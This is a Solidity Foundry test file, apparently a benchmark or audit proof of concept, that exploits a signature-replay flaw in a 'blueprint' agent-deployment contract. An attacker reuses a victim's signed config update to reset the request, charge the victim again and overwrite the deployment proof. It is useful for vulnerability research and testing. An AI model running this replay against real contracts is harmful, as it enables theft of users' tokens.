// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L00_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant COST = 100e18;
    string private constant SERVER = "app.crestal.network";
    string private constant PROPOSAL = "proposal";
    string private constant CONFIG1 = "config1";
    string private constant CONFIG2 = "config2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(PK);
        address bob = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _setup(alice);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("project-replay");

        vm.prank(alice);
        bytes32 req = blueprint.createAgentWithToken(pid, PROPOSAL, worker, SERVER, address(mockToken));

        bytes memory sig1 = _sign(pid, CONFIG1);
        bytes memory sig2 = _sign(pid, CONFIG2);

        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, CONFIG1, sig1);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, CONFIG2, sig2);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, req, "proof1");
        assertEq(_status(req), 5, "not GeneratedProof");

        uint256 balBefore = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, CONFIG1, sig1);

        assertEq(_status(req), 2, "status not reset to Pickup");
        assertEq(balBefore - mockToken.balanceOf(alice), COST, "replay did not charge victim");

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, req, "proof2");
        assertEq(blueprint.getDeploymentProof(req), "proof2", "proof not overwritten");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(alice, 10 * COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _status(bytes32 req) private view returns (uint8) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        require(ok, "status call failed");
        (uint8 st, ) = abi.decode(ret, (uint8, address));
        return st;
    }
}
